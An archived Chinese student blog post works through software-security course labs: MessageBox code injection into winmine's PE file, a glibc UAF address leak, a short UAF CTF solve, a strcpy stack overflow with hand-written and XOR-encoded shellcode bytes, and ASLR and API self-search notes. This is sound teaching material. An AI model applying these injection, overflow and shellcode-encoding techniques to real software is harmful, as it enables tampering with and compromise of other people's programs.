---
title: 软件安全实验1-6详解
author: xyy9233
blog_name: 求知欲，好奇心，勇毅前行
blog_url: https://xyy9233.github.io/
source_url: https://xyy9233.github.io/2024/12/23/ruan-jian-an-quan
published_at: '2024-12-23'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- 软件安全实验1-6详解
- 求知欲
- 好奇心
- 勇毅前行
summary: 软件安全实验1-6详解太喜欢这门课，而且是越写实验越好玩！找到了《软件安全：漏洞利用及渗透测试》这本书，其中有更多的实验，打算在之后的寒假慢慢补上。 或许也是想给学弟学妹留下点什么，就结合了一些班里同学问过我的一些问题或者可能会出问题的点，
license: 版权归原作者所有
content_hash: sha256:ad73fd4236f58f0017b4eb6ec50641de0cf0666382c32844f7c4bc909c3ccd16
---

> **原文标题**：软件安全实验1-6详解
> **作者 / 博客**：xyy9233（[求知欲，好奇心，勇毅前行](https://xyy9233.github.io/)）
> **原文链接**：<https://xyy9233.github.io/2024/12/23/ruan-jian-an-quan>
> **发布日期**：2024-12-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[Re Pwn](/tags/Re-Pwn/)

发布日期:   2024-12-23

---

太喜欢这门课，而且是越写实验越好玩！找到了《软件安全：漏洞利用及渗透测试》这本书，其中有更多的实验，打算在之后的寒假慢慢补上。

或许也是想给学弟学妹留下点什么，就结合了一些班里同学问过我的一些问题或者可能会出问题的点，打算详细的把这个实验 是什么、为什么、怎么做告诉大家。

同时也希望大家在实验过程中有一些自己的思考和感悟，欢迎批评指正。

## 实验一：**PE**文件代码注入实验（winmine）

> 通过本实验，预期达到以下实验目的：
>
> 1. 熟悉PE文件格式。
> 2. 复习汇编语言常见指令。
> 3. 学习查看，编辑，保存PE文件。
> 4. 熟练使用LoadPE和OllyDbg调试工具。

### **一．** **实验步骤**

#### 1. 首先了解PE文件格式：

查资料：PE 全称是 Portable Executable，即可移植的可执行文件，是 Windows 操作系统下可执行文件的总称，是用于存储可执行文件 (exe, scr)、动态链接库 (dll, oxc, cpl) 和驱动程序 (sys, vxd) 的标准文件格式。

PE 文件结构复杂而丰富，它包含了可执行文件的所有必要信息，以便操作系统正确加载和执行程序。

##### **通过这个扫雷程序了解PE文件结构：**

###### - **DOS**头（DOS Header+ DOSStub）

PE 文件的开头通常包含一个 DOS 头，用于向后兼容早期的 MS-DOS 操作系统，使得 DOS 识别出这是有效的执行体，然后运行紧随之后的是 DOS Stub

DOS Header 由一个 0x40 大小的 IMAGE_DOS_HEADER 结构体组成：

```c
typedef struct _IMAGE_DOS_HEADER {      // DOS .EXE 文件头结构体
    WORD   e_magic;       // 标识符，用于确认这是MZ格式的文件，值为0x5A4D
    WORD   e_cblp;                      // 文件中最后一个扇区的字节数
    WORD   e_cp;                        // 文件中的扇区总数
    WORD   e_crlc;                      // 重定位表中的条目数
    WORD   e_cparhdr;                   // 文件头的大小，以16字节为单位
    WORD   e_minalloc;               // 程序加载时所需的最小额外内存段落数
WORD   e_maxalloc;                // 程序加载时所需的最大额外内存段落数
WORD   e_ss;                        // 初始堆栈段选择子（段地址）
    WORD   e_sp;                        // 初始堆栈指针值
    WORD   e_csum;                      // 校验和，用于检验文件的完整性
    WORD   e_ip;                        // 初始指令指针（IP值）
    WORD   e_cs;                        // 初始代码段选择子（段地址）
    WORD   e_lfarlc;                    // 文件中重定位表的偏移量
    WORD   e_ovno;                      // 覆盖号，用于实现覆盖功能
    WORD   e_res[4];                    // 保留字段，供未来使用
    WORD   e_oemid;                     // OEM标识符，用于特定于OEM的扩展
WORD   e_oeminfo;                   // OEM信息，供OEM使用
    WORD   e_res2[10];                  // 保留字段，供未来扩展使用
    LONG   e_lfanew;       // 指向新EXE（PE）头的偏移量，从文件开始处计算
} IMAGE_DOS_HEADER, *PIMAGE_DOS_HEADER;
```

其中主要关注 e_magic 和 e_lfanew 这两个成员变量。e_magic 位于文件首，其值对应的 ASCII 为 MZ，标识该文件为可执行文件；e_lfanew 的值表示 PE 头的偏移地址

![image-20250102110126597](./images/01.webp)

DOS Stub 在多数情况下由汇编器/编译器**自动生成**，由代码和数据混合而成，大小不固定，在不支持 PE 文件格式的操作系统中，它将简单显示一个错误提示。不需要过多关注，在 Windows OS 下不会运行这部分代码，但在DOS环境中可以运行。

- **NT**头

NT 头是 PE 文件的核心部分，也是 PE 头的一部分，包含了有关可执行文件的重要信息。PE 头的开始位置由 DOS 头中的 e_lfanew 字段指定。在 32 位下这个结构体由一个 0xf8 大小的 IMAGE_NT_HEADERS 结构体组成，该结构中包含了 PE 文件被载入内存时需要用到的重要域，该结构体的大小为0xf8字节，如下：

```c
typedef struct _IMAGE_NT_HEADERS {
    DWORD Signature;  // PE签名，0x4字节
    IMAGE_FILE_HEADER FileHeader;  // PE头，0x14字节
    IMAGE_OPTIONAL_HEADER32 OptionalHeader;  // PE可选头
} IMAGE_NT_HEADERS32, *PIMAGE_NT_HEADERS32;
```

![image-20250102110145872](./images/02.webp)

50 45 00 00 PE签名

4C 01 CPUMachine码

03 00 节区数目

0B 01 之后是可选头

0B 01可选头类型

21 3E 程序入口

指向程序入口RVA

0x10C 镜像基址

0x110 0x114对齐大小

0x120主子系统版本号

0x128镜像中内存大小

###### - **节表区：**

*节表描述了 PE 文件中各个节的布局和属性，其位于 NT 头之后，也是 PE 头的最后一个部分：

*节区表记录了 PE 文件中所有节区的相关属性，节区表由一系列的 IMAGE_SECTION_HEADER 结构排列而成，每个结构用来描述一个节，结构的排列顺序和它们描述的节在文件中的排列顺序是一致的。全部有效结构的最后以一个空的 IMAGE_SECTION_HEADER 结构作为结束，所以节表中 IMAGE_SECTION_HEADER 结构数量等于节的数量加一。IMAGE_SECTION_HEADER 结构体大小为 0x28 字节

###### **- PE** **文件其余特定区域：**

再继续往下便是真真正正的 text 节，data 节，rsrc 节。

**一个典型的PE文件中包含的节如下：**

（1）.text：由编译器产生，存放着二进制的机器代码，也是我们反汇编和调试的对象。

（2）.data: 初始化的数据块，如宏定义、全局变量、静态变量等。

（3）.idata：可执行文件所使用的动态链接库等外来函数与文件的信息, 即输入表。

（4）.rsrc: 存放程序的资源，如图标、菜单等。

除此以外，还可能出现的节包括“.reloc”、“.edata”、“.tls”、“.rdata”等。

# 数据目录表、导入表、导出表、资源表、重定位表、甚至还有其他自定义部分，如 TLS 表（线程局部存储表）、加载配置表 (Load Configuration Table) 等，这些部分包含了各种附加信息和配置…

![image-20250102110154522](./images/03.webp)

![image-20250102110159455](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20250102110159455.png)

###### - **导入表&导出表**

在 Windows 程序逆向中，我们能从这两个表中获取到许多非常重要信息

**导入表（****IAT表）****：**

由于入口地址的不确定性，程序在不同的电脑上很有可能会出错，为了解决程序的兼容问题，操作系统就必须提供一些措施来确保程序可以在其他版本的Windows操作系统，以及DLL版本下也能正常运行。这时IAT表就应运而生了。

每个 exe 或者 dll 一般都会有它的导入表，记录了其自身会使用到的其他模块导出的函数。即记录调用了哪些模块 (dll)，以及调用了它里面的哪些函数

导入表的意义是确定 PE 文件依赖哪个模块的哪个函数，以及确定模块加载进内存后具体函数的地址一个导入表的大小是 0x14 字节，

**导入表跟导出表不同，导出表只有一个，里面有子表进行记录。而导入表是依赖每的一个模块都会有一个对应的导入表**

**导出表：**记录导出符号的地址、名称、序号。一般来说**需要提供功能的二进制程序（一般为 dll 文件）才会有导出表**，可以通过导出表分析如下信息：

1. 此动态链接库文件提供了什么功能
2. 向调用者提供输出函数（供使用者调用的函数）在模块中的起始地址

**导入表中需要重点关注的三个成员：**

- **DUMMYUNIONNAME & FirstThunk**
  这两个成员用于确定依赖的函数的名称。DUMMYUNIONNAME 指向 INT (导入名称表, Improt Name Table)；FirstThunk 指向 IAT（导入地址表, Improt Address Table, 类似 elf 的 GOT 表）

![image-20250102110208798](./images/04.webp)

- ###### **Name**

用于确定依赖的模块的名字。记录一个 RVA 地址，指向依赖的模块的名字（如”xx.dll”）这个字符串

在逆向分析中，我们可以通过 dll 名和 dll 导出函数的名字得到这个函数的地址，当然也可以通过代码获取，有很多 API 可供我们进行调用，如下

1. 通过 Loadlibrary(GetModelHandle) 将 dll 模块映射进内存并返回一个可以被 GetProcAddress 函数使用的句柄
2. 利用 GetProcAddress 函数获得 dll 的加载地址，然后遍历导出表就可以得到函数地址

##### - 这里还需要提及的一个概念：**虚拟内存：**

* 在Windows系统中，在运行PE文件时，操作系统会自动加载该文件到内存，并为其映射出4GB的虚拟存储空间，然后继续运行，这就形成了所谓的进程空间。用户的PE文件被操作系统加载进内存后，PE对应的进程支配了自己独立的4GB虚拟空间。在这个空间中定位的地址称为虚拟内存地址（Virtual Address，VA）。

静态分析工具看到的PE文件中某条指令位置是相对于磁盘文件而言的，即所外的文件偏移。而动态调试时，我们才能知道这条指令在内存中所处的位置，即虚拟内存地址

**PE文件地址和虚拟内存地址之间映射关系的几个重要概念：**

- 文件偏移地址（File Offset）

  数据在PE文件中的地址叫文件偏移地址，是文件在磁盘上存放时相对文件开头的偏移。
- 装载基址（Image Base）

  PE装入内存时的基地址。默认情况下，EXE文件在内存中的基地址是0x00400000，DLL文件是0x10000000。这些位置可以通过修改编译选项更改。
- 虚拟内存地址（Virtual Address， VA）

PE文件中的指令被装入内存后的地址。

- 相对虚拟地址（Relative Virtual Address， RVA）

相对虚拟地址是内存地址相对于映射基址的偏移量。

**一个很重要的概念！！下一个实验也用到了：**

在默认情况下，一般PE文件的0字节将对映射到虚拟内存的0x00400000位置，这个地址就是所谓的装载基址（Image Base）。

文件偏移是相对于文件开始处0字节的偏移，RVA（相对虚拟地址）则是相对于装载基址0x00400000处的偏移。由于操作系统在进行装载时“基本”上保持PE中的各种数据结构，所以文件偏移地址和RVA有很大的一致性。

之所以说“基本”上一致是因为还有一些细微的差异。这些差异是由于文件数据的存放单位与内存数据存放单位不同而造成的。

（1）PE文件中的数据按照磁盘数据标准存放，以0x200字节为基本单位进行组织。当一个数据节（section）不足0x200字节时，不足的地方将被0x00填充：当一个数据节超过0x200字节时，下一个0x200块将分配给这个节使用。因此PE数据节的大小永远是0x200的整数倍。

（2）**当代码装入内存后，将按照内存数据标准存放，并以0x1000字节为基本单位进行组织。类似的，不足将被补全，若超出将分配下一个0x1000为其所用。因此，内存中的节总是0x1000的整数倍。**

#### 2. 汇编常见指令

**在汇编语言中，主要有以下几类类寄存器：**

·4个数据寄存器(EAX、EBX、ECX和EDX)

·2个变址寄存器(ESI和EDI) 2个指针寄存器(ESP和EBP)

·6个段寄存器(ES、CS、SS、DS、FS和GS)

·1个指令指针寄存器(EIP) 1个标志寄存器(EFlags)

#### 3. 实验操作：

检查程序加壳情况：

![image-20250102110219735](./images/05.webp)

用OllyDBG打开扫雷程序：

![image-20250102110224098](./images/06.webp)

程序停在了0x01003E21的位置，这个就是程序的入口点。同样也可以通过LordPE，得知程序RVA为0x01003E21，同样可以看到装载基址是0x01000000（这里可以看出扫雷程序是C++编写)；右侧寄存器EIP值0x01003E21后标识ModuleEntryPoint！

![image-20250102110229117](./images/07.webp)

往下翻可以看到相关的导入表动态连接库及其相关函数信息：

![image-20250102110234157](./images/08.webp)

往下翻可以看到大量空白代码区域，这段区域.data是代码区，如果我们在这里植入代码，再修改PE文件跳转入口，可以实现相关的植入代码执行

我们看MessageBox：

![image-20250102110239218](./images/09.webp)

以下我们编辑注入代码：

因为我们选择的A类函数，我们直接编辑db类型的ascii码即可，输入后按A分析。

我们可以注意到，每行语句后都留有00，因为字符串后面是需要结束符0x00的。

题目要求弹框后进入正常运行，所以我们需要先调用弹窗函数，再跳转到一开始的程序入口位置。

在输入汇编指令call MessageBoxA、jmp start后能直接识别，是因为PE文件中已经有这个函数的相关分析，直接引用。

下面是修改后的状态：

![image-20250102110246160](./images/10.webp)

用**PEeditor修改程序入口为0x1004ABF**，注入成功！

![image-20250102110251380](./images/11.png)

![image-20250102110257267](./images/12.png)

**点击保存，运行程序，弹出弹窗，运行程序。**

![image-20250102110302765](./images/13.webp)

**如果用IDA修改：**

![image-20250102110308766](./images/14.webp)

查壳

首先在数据段找一段空白处插入字符串：

![image-20250102110314365](./images/15.webp)

找一段有可执行权限的内存注入指令，调用 call MessageBoxA 需要通过动态调试查看相应函数在动态链接库的地址

很糟糕，动调也没看到这个函数：（运行环境win11）

![image-20250102110320440](./images/16.webp)

这里我们改用MessageBoxW，unicode输入：

*+长度可以定义dw长度：

![image-20250102110325088](./images/17.webp)

像刚刚ollygbd里一样修改：

![image-20250102110330240](./images/18.webp)

记录程序入口01005403（修改刚刚的rva

这里我们用010editor直接修改程序入口点

![image-20250102110344041](./images/19.webp)

## **实验二：基于UAF漏洞泄漏glibc基地址实验**

> 程序编译开启了随即地址保护，为了使前后一致，都使用的同一次实验截图

这里是运行源代码：

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
int main(){
char *p = malloc(0x80); //这里*p是申请的堆的地址 的地址
printf("p = %p\n", p); //print申请的堆地址 的地址
free(p);
printf("*p = %p\n",*(void **)p); //print 申请的堆地址的地址
printf("main_arena=%p\n",*(void **)p-88);
printf("libc base=%p\n",*(void **)p–88–0x3c4b20);
return 0;
}
```

运行即可得到：

```cmd
p = 0x1b5b010
*p = 0x7f5a925c4b78
main_arena = 0x7f5a925c4b20
libc base = 0x7f5a92200000
```

### 如何正确运行：

实验要求：64位Ubuntu 16.04操作系统，glibc-2.23.

因为不同的可执行文件对于libc版本有不同的要求，为了不用遇到一个类型的libc装一个类型的libc，这里用glibc-all-in-one工具进行版本管理
（如果只做这一次实验，推荐是直接装glibc2.23）

```cmd
┌──(kali㉿kali)-[~/glibc-all-in-one]
└─$ cat list
2.23-0ubuntu11.3_amd64
2.23-0ubuntu11.3_i386
2.23-0ubuntu3_amd64
2.23-0ubuntu3_i386
2.27-3ubuntu1.5_amd64
2.27-3ubuntu1.5_i386
2.27-3ubuntu1.6_amd64
2.27-3ubuntu1.6_i386
2.27-3ubuntu1_amd64
2.27-3ubuntu1_i386
2.31-0ubuntu9.16_amd64
2.31-0ubuntu9.16_i386
2.31-0ubuntu9_amd64
2.31-0ubuntu9_i386
2.35-0ubuntu3.8_amd64
2.35-0ubuntu3.8_i386
2.35-0ubuntu3_amd64
2.35-0ubuntu3_i386
2.37-0ubuntu2.2_amd64
2.37-0ubuntu2.2_i386
2.37-0ubuntu2_amd64
2.37-0ubuntu2_i386
2.38-1ubuntu6.3_amd64
2.38-1ubuntu6.3_i386
2.38-1ubuntu6_amd64
2.38-1ubuntu6_i386
2.39-0ubuntu8.3_amd64
2.39-0ubuntu8.3_i386
2.39-0ubuntu8_amd64
2.39-0ubuntu8_i386
2.40-1ubuntu1_amd64
2.40-1ubuntu1_i386

┌──(kali㉿kali)-[~/glibc-all-in-one]
└─$ ./download 2.23-0ubuntu11.3_amd64
Getting 2.23-0ubuntu11.3_amd64
--> Downloaded before. Remove it to download again.
```

接着用patchelf修改本地程序链接libc版本：

```cmd
┌──(kali㉿kali)-[~/Desktop]
└─$ patchelf --set-rpath /home/kali/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/ test

┌──(kali㉿kali)-[~/Desktop]
└─$ patchelf --set-interpreter /home/kali/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/ld-2.23.so  test

┌──(kali㉿kali)-[~/Desktop]
└─$ ./test
p = 0x1b5b010
*p = 0x7f5a925c4b78
main_arena = 0x7f5a925c4b20
libc base = 0x7f5a92200000
```

### 如何快速证明main_arena和libc_base输出是正确的位置：

#### libc_base:

这里我是用IDA远程连接kali动态调试：

此时我们点击malloc函数 跳入函数调用表 再点击进入libc函数 最后点击就是malloc函数的位置

![image-20241222191930083](./images/20.webp)

往上翻可以看到libc_base地址 0x7f5a92200000

![image-20241222192014019](./images/21.webp)

#### main_arena:

main_arena中布局为 88位 ，第一个申请的unsorted的堆的位置-0x88就是main_arena位置

---

### 对每一块的解释

**以下是对每一块我不理解的东西的一些解释，探索过程是从后往前的，但是解释是从前往后的，所以最后一块写了很多多余的东西，找到自己想知道的就行。**

### 为什么要申请0x80大小的malloc：

一个快速的了解堆：[堆漏洞挖掘中的bins分类(fastbin、unsorted bin、small bin、large bin)](https://blog.csdn.net/qq_41453285/article/details/96865321)

一个极致详细的了解堆：[glibc heap——从入门到入土 ](<http://jmpcliff.top/2124/04/21/Blog/Pwn/pwn> note/glibc-heap/glibc heap从入门到入土/)

fastbins为单链表存储。unsortedbin、smallbins、largebins都是双向循环链表存储。

free掉的chunk，如果大小在0x20~0x80之间会直接放到fastbins上去，大于0x80的会放到unsortedbin上，然后进行整理。

我们要利用这个双向循环列表的unsorted特性，来对UAF进行实验，这就是为什么选择申请0x80的大小

### 为什么要找main_arena的位置

UAF——Use after free([Use After Free - CTF Wiki](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/use-after-free/))

程序在创建堆的时候是会调用__malloc_hook的，这里如果我们将这个hook的指向地址替换为可控制的程序函数地址就可以执行我们需要的shellcode，所以我们需要定位__malloc_hook，而在libc-2.23中，hook的位置是main_arena的位置减0x10

### 怎么找到Main_arena位置呢/为什么-88？

##### 首先我们需要知道什么是arena:

这篇博客写的很清楚：[什么是Arena](https://dongshao.blog.csdn.net/article/details/96846067?fromshare=blogdetail&sharetype=blogdetail&sharerId=96846067&sharerefer=PC&sharesource=diaoqi599&sharefrom=from_link)

管理堆的部分程序称为**堆管理器**，堆管理器处于用户程序与内核中间，其工作为malloc和free（分配和回收堆空间）

堆的glibc实现包括struct _heap_info，struct malloc_state，struct malloc_chunk这3个结构体。

**Arena就是来管理线程中这些堆的信息**

一个线程只有一个arena，并且这些线程的arnea都是独立的不是相同的。**主线程的arnea称为main_arena**，相对子线程为thread_arena

##### Arena实现的struct malloc_state:

```c
struct malloc_state
{
  /* Serialize access.  */
  __libc_lock_define (, mutex);  //mutex锁 //4字节

  /* Flags (formerly in max_fast).  */
  int flags;  //4字节
//##########8字节############
  /* Set if the fastbin chunks contain recently inserted free blocks.  */
  /* Note this is a bool but not all targets support atomics on booleans.  */
  int have_fastchunks;

  /* Fastbins */
  mfastbinptr fastbinsY[NFASTBINS];// 看代码下面的解释1  一共80字节
//##########88字节############
  /* Base of the topmost chunk -- not otherwise kept in a bin */
  mchunkptr top;  //8字节

  /* The remainder from the most recent split of a small request */
  mchunkptr last_remainder;//8字节
//##########96字节############
  /* Normal bins packed as described above */
  mchunkptr bins[NBINS * 2 - 2];  //<---这里是我们存入的点 //看下面解释2

  /* Bitmap of bins */
  unsigned int binmap[BINMAPSIZE];

  /* Linked list */
  struct malloc_state *next;

  /* Linked list for free arenas.  Access to this field is serialized
     by free_list_lock in arena.c.  */
  struct malloc_state *next_free;

  /* Number of threads attached to this arena.  0 if the arena is on
     the free list.  Access to this field is serialized by
     free_list_lock in arena.c.  */
  INTERNAL_SIZE_T attached_threads;

  /* Memory allocated from the system in this arena.  */
  INTERNAL_SIZE_T system_mem;
  INTERNAL_SIZE_T max_system_mem;
};
```

###### **解释1**

要求**mfastbinptr fastbinsY[NFASTBINS];**

![image-20241222231212774](./images/22.webp)

先求MAX_FAST_SIZE，进入SIZE_SZ

![image-20241222231144255](./images/23.webp)

SIZE_SZ为8字节，所以这时候MAX_FAST_SIZE就是0xA0

![image-20241222231026224](./images/24.webp)

request2size(0xA0)//将需求size转换为申请的chunk_size–> 0xB0

fastbin_index(0xB0)+1 —> 0xB-2+1=0xA

![image-20241222231454155](./images/25.webp)

一个int8字节，0xA*8 = 0x50

![image-20241222231722937](./images/26.webp)

###### 解释2

```c
  /* Base of the topmost chunk -- not otherwise kept in a bin */
  mchunkptr top;  //8字节

  /* The remainder from the most recent split of a small request */
  mchunkptr last_remainder;//8字节
//##########96字节############
  /* Normal bins packed as described above */
  mchunkptr bins[NBINS * 2 - 2];
```

[关于bins中的1mol东西](<http://jmpcliff.top/2124/04/21/Blog/Pwn/pwn> note/glibc-heap/glibc heap从入门到入土/#bins数组)

### 为什么减0x3c4b20？

知道了刚刚那些奇奇怪怪的东西，自然也就知道为什么了。

以下是刚拿到这个代码时提出的问题，在逆向探究时候，部分解释根据逻辑顺序放到了上面。

先定位libc-2.23中的0x3C4B20位置，看看有什么：

![image-20241222202458997](./images/27.webp)

欸？上面怎么是malloc_hook呢？而且只差了0x10的偏移，搜搜[malloc_hook 研究.](https://blog.csdn.net/hejinjing_tom_com/article/details/124007460?fromshare=blogdetail&sharetype=blogdetail&sharerId=124007460&sharerefer=PC&sharesource=diaoqi599&sharefrom=from_link)

文中指出，__malloc_hook是glibc定义的一组变量，即函数指针，由此去调用对应的函数，所以称为hook，在运行的程序中（也只有运行中的程序才能看到，因为堆是动态分配）也能看到，

![image-20241222202727214](./images/28.webp)

我们反编译libc-2.23.so文件，对照着看：

先来到*p的地址，因为我们开辟了0x80大小的位置，所以不会在fastbin中分配（fastbin大小为0x58，也就是80）

`char *p = malloc(0x80);`

[malloc的行为](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/heap-overview/?h=malloc#malloc)——malloc 函数返回对应大小字节的内存块的指针，所以*p是这个堆的地址

![image-20241222201326842](./images/29.webp)

**以上是我对UAF实验中这段代码和代码行为的全部问题与探索。**

### 整点好玩儿的UAF-pwn题

#### [NISACTF 2022]UAF

看到backdoor！但这个后门函数没有被调用，所以我们在传入sh之后还需要调用这个函数

![image-20250102222043139](./images/30.webp)

page[0]不可写，这就要利用UAF来绕过对page 0写的限制：

申请page 0后释放，再申请page 1，此时获得的指针还是指向之前分配给的page 0

修改page 0中的内容，show展示page 0，即可调用通过payload篡改的地址，即后门函数，getshell！

![image-20250102224910622](./images/31.webp)

![image-20250102225125722](./images/32.webp)

### 后话

结束！爽了！彻底搞清楚了！！！！！从吃饭回来到0点！

（鞠躬！

感谢Jmp.Cliff师傅对struct malloc_state的超详细解读和队友对于我各种奇怪的问题的解答）

## **实验三：Shellcode编写实验**

### 一． 实验环境

Windows XP操作系统。

### 二． 实验目的

基于给定的示例程序：

1. 分析代码并理解存在的缓冲区溢出漏洞
2. 编写shellcode利用发现的缓冲区溢出漏洞实现一个弹出对话框的功能

### 三． 实验步骤

弄清楚程序有几个输入点，这些输入将最终会当作哪个函数的第几个参数读入到内存的那一个区域，哪一个输入会造成栈溢出，在复制到栈区的时候对这些数据有没有额外的限制等。调试之后还要计算函数返回地址距离缓冲区的偏移并淹没之，选择指令的地址，最终制作出一个有攻击效果的“承载”着shellcode的输入字符串。

这里分析上课提到的函数：

```c
#include <stdio.h>
#include <windows.h>
#define REGCODE "12345678"
int verify (char * code)
{
	int flag;
	char buffer[44];
	flag=strcmp(REGCODE, code);
	strcpy(buffer, code);
	return flag;
}
void main()
{
	int vFlag=0;
	char regcode[1024];
	FILE *fp;
	LoadLibrary("user32.dll");
	if (!(fp=fopen("reg.txt","rw+")))
		exit(0);
	fscanf(fp,"%s", regcode);
	vFlag=verify(regcode);
	if (vFlag)
		printf("wrong regcode!");
	else
		printf("passed!");
	fclose(fp);
}
```

**分析程序代码是否存在漏洞，若存在则**

#### **如何利用漏洞实现执行任意代码（例如弹出一个对话框）？**

Verify函数的缓冲区44个字节，拿过来上课的ppt中栈帧结构，改一下：

![img](./images/33.webp)

可以看到这里的漏洞在strcpy

为了能覆盖返回地址，需要在reg.txt中至少写入：buffer（44字节）+flag（4字节）+前EBP值（4字节），也就是53-56字节才是要淹没的地址。

MessageBox在第一次实验报告中简单的提及，这里说汇编语言调用MessageBoxA的步骤：

（1）装载动态链接库user32.dll。MessageBoxA是动态链接库user32.dll的导出函数。虽然大多数有图形化操作界面的程序都已经装载了这个库，但是我们用来实验的consol版并没有默认加载它。

（2）在汇编语言中调用这个函数需要获得这个函数的入口地址。

（3）在调用前需要向栈中按从右向左的顺序压入MessageBoxA的4个参数。

为了让植入的机器代码更加简洁明了，我们在实验准备中构造漏洞程序的时候已经人工加载了user32.dll这个库，所以第一步操作不用在汇编语言中考虑。

##### 第一步：获得函数入口地址

有两种方式，第一是根据工具和偏移来计算函数入口（user32.dll 的基地址为0x77D10000，MessageBoxA的偏移地址为0x000407EA。基地址加上偏移地址就得到了MessageBoxA函数在内存中的入口地址：0x 77D507EA。）；另一个方法，使用代码来获取相关函数地址，在C/C++语言中，GetProcAddress函数检索指定的动态链接库（DLL）中的输出库函数地址。如果函数调用成功，返回值是DLL中的输出函数地址。函数原型如下：

```c
FARPROC GetProcAddress(
  HMODULE hModule,    // DLL模块句柄
  LPCSTR lpProcName   // 函数名
);
```

参数hModule包含此函数的DLL模块的句柄。LoadLibrary、AfxLoadLibrary或者GetModuleHandle函数可以返回此句柄。参数lpProcName是包含函数名的以NULL结尾的字符串，或者指定函数的序数值。如果此参数是一个序数值，它必须在一个字的低字节，高字节必须为0。FARPROC是一个4字节指针，指向一个函数的内存地址，GetProcAddress的返回类型就是FARPROC。如果你要存放这个地址，可以声明以一个FARPROC变量来存放。

```c
#include <windows.h>
#include <stdio.h>
int main()
{
        HINSTANCE LibHandle;
        FARPROC ProcAdd;
        LibHandle = LoadLibrary("user32");
        //获取user32.dll的地址
        printf("user32 = 0x%x \n", LibHandle);
        //获取MessageBoxA的地址
        ProcAdd=(FARPROC)GetProcAddress(LibHandle,"MessageBoxA");
        printf("MessageBoxA = 0x%x \n", ProcAdd);
        getchar();
        return 0;
}
```

运行上述代码后，同样可以得到MessageBoxA函数在内存中的入口地址：0x77D507EA。

![img](./images/34.webp)

##### **对应汇编代码**

参考ppt里的函数调用汇编代码：

![img](./images/35.webp)

```
Shellcode( push 0的机器码会出现0x00，会造成字符串读取截断。)
_asm{
	xor ebx,ebx
	push ebx
	push ebx
	push ebx
	push ebx
	mov eax,0x77d507ea
	call eax
}
```

机器码：（右下角）

![img](./images/36.webp)

![img](./images/37.webp)

拿出来，换个格式，很好的替换方法：

![img](./images/38.webp)

##### **机器码**

shellcode = \x33\xDB\x53\x53\x53\x53\xB8\xEA\x07\xD5\x77\xFF\xD0

![img](./images/39.webp)

##### **验证机器代码**

可以运行

```
_asm
{
xor ebx,ebx
push ebx
push 0x797978
mov eax, esp
push ebx
push eax
push eax
push ebx
mov eax, 0x77d507ea
call eax
}
   return 0;
}
```

![img](./images/40.webp)

接下来就可以利用这个Shellcode来实现漏洞的利用了。

##### **自己编写调用Messagebox输出自定义字符的Shellcode：**

**根据以上操作，继续**

\x33\xDB\x53\x68\x78\x79\x79\x00\x8B\xC4\x53\x50\x50\x53\xB8\xEA\x07\xD5\x77\xFF\xD0

![img](./images/41.webp)

![img](./images/42.webp)

神奇。

##### **加密shellcode **

**这里使用**异或编码

**有些需要注意：**在选取编码字节时，不可与已有字节相同，否则会出现0。

![img](./images/43.webp)

- 很好的和0x07异或，orz哭了

![img](./images/44.webp)

加密后shellcode：

\x3B\xD3\x5B\x60\x70\x71\x71\x08\x83\xCC\x5B\x58\x58\x5B\xB0\xE2\x0F\xDD\x7F\xF7\xD8

动态调试看程序在返回时，需要跳转的位置：

![img](./images/45.webp)

往后执行，跳转到高亮的后一个单位0x4012C9，所以需要 ret+1

![img](./images/46.webp)

跳过来了

![img](./images/47.webp)

![img](./images/48.webp)

这里是增加了一个变量int length，导致ret距离main多4字节，也可如图中所示代码修改：

![img](./images/49.webp)

Ppt中有提到，直接将shellcode写为 “加密的指令和解密代码的汇编”，感觉会比我的操作更简单一点：

运行抓到如下程序的机器码：

![img](./images/50.webp)

![image-20250102110456835](./images/51.webp)

## **实验四：API自搜索技术**

### 一． 实验环境

Windows10操作系统。

### 二． 实验目的

\1. 掌握ASLR安全防护机制；

\2. 掌握API自搜索技术；

\3. 学会在Windows10环境下弹出对话框需要的步骤。

### 三． 实验步骤

#### ASLR安全防护机制：

ASLR是地址空间分布随机化的简称，通过将系统关键地址随机化，使得之前硬编码shellcode失效。Shellcode需要调用一些系统函数才能实现系统功能达到攻击目的，而这些函数地址一般为 系统dll、可执行文件本身、栈数据或者PEB（进程环境块）中**固定调用地址**。

在Windows Vista上，当程序启动将执行文件加载到内存时，操作系统通过内核模块提供的ASLR功能，**在原来映像基址的基础上加上一个随机数作为新的映像基址**。随机数的取值范围限定为1至254，并保证每个数值随机出现。

ASLR通过增加随机偏移，使得很多攻击变得非常困难。但是，ASLR技术存在很多脆弱性，包括：

（1）为了减少虚拟地址空间的碎片，操作系统把随机加载库文件的地址限制为**8位**，即地址空间为256，而且随机化发生在地址前两个最有意义的字节上；

（2）很多应用程序和DLL模块并没有采用/DYNAMICBASE的编译选项；

（3）很多应用程序**使用相同的系统DLL文件**，这些系统DLL加载后地址就确定下来了，对于本地攻击，攻击者还是很容易就能获得所需要的地址，然后进行攻击。

针对这些缺陷，还有一些其他绕过方法，比如**攻击未开启地址随机化的模块（作为跳板）（利用ESP寄存器特性，返回地址动态定位）、堆喷洒技术（slide code-noooop）、部分返回地址覆盖法**等。

#### API自搜索技术

随着系统版本的变化，很多函数的地址也会随之变化，之前我们采用硬编址的方式来调用API函数，可能调用就失效了，这里我们编写shellcode必须具备动态的自动搜索所学的API函数地址能力，这个就是**API自搜索技术。**

·MessageBoxA位于user32.dll中，用于弹出消息框。

·ExitProcess位于kernel32.dll中，用于正常退出程序。所有的Win32程序都会自动加载ntdll.dll以及kernel32.dll这两个最基础的动态链接库。

·LoadLibraryA位于kernel32.dll中，并不是所有的程序都会装载user32.dll，所以**在调用MessageBoxA之前，应该先使用LoadLibrary(“user32.dll”)装载user32.dll**。

这里是通用型shellcode编写的步骤：（老师上课的ppt）

![image-20250102111059012](./images/52.webp)

难点主要在1-3步，

##### **第一步：定位kernel32.dll位置：**

![image-20250102111106538](./images/53.webp)

Ppt中的这个图可以更直观的理解这个流程：

